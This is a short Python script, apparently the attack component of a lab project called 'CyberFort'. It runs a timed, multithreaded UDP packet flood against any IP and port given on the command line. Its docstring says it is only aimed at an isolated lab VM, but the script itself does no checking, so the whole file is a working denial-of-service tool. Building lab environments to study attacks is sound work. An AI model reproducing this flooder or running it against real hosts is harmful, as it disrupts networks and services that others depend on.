"""
CyberFort — the attack, as a standalone process.

Runs a timeboxed UDP packet flood at the target VM and then exits. It lives in
its own process (launched by vm_lab.launch_attack) so the flood can never
starve or crash the Flask web server.

    python flood.py <target_ip> <port> <duration_seconds> [threads]

Only ever points at the isolated host-only target; vm_lab checks isolation
before launching it.
"""

import socket
import sys
import threading
import time


def main() -> None:
    target_ip = sys.argv[1]
    port = int(sys.argv[2])
    duration = float(sys.argv[3])
    threads = int(sys.argv[4]) if len(sys.argv) > 4 else 8

    deadline = time.time() + duration
    payload = b"X" * 1024

    def worker() -> None:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while time.time() < deadline:
            try:
                s.sendto(payload, (target_ip, port))
            except OSError:
                # e.g. ICMP port-unreachable surfacing as a reset — keep going
                pass
        s.close()

    ts = [threading.Thread(target=worker, daemon=True) for _ in range(threads)]
    for t in ts:
        t.start()
    for t in ts:
        t.join()


if __name__ == "__main__":
    main()
